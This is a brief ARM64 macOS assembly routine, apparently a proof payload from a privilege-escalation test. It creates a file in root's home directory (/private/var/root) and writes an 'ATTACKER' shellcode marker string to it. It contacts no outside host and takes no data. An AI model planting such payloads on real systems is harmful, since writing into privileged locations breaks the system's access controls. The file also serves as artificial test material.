.text
.global _main_shell
_main_shell:
    adr x0, path
    mov x1, #0x601
    mov x2, #0x1A4
    mov x16, #5
    svc #0x80
    mov x3, x0
    adr x1, msg
    mov x2, #40
    mov x0, x3
    mov x16, #4
    svc #0x80
    mov x0, x3
    mov x16, #6
    svc #0x80
    mov x0, #0
    ret
path:
    .asciz "/private/var/root/esc2009-shellcode-proof"
msg:
    .ascii "ATTACKER-NATIVE-ARM64-SHELLCODE-ESC2-009"
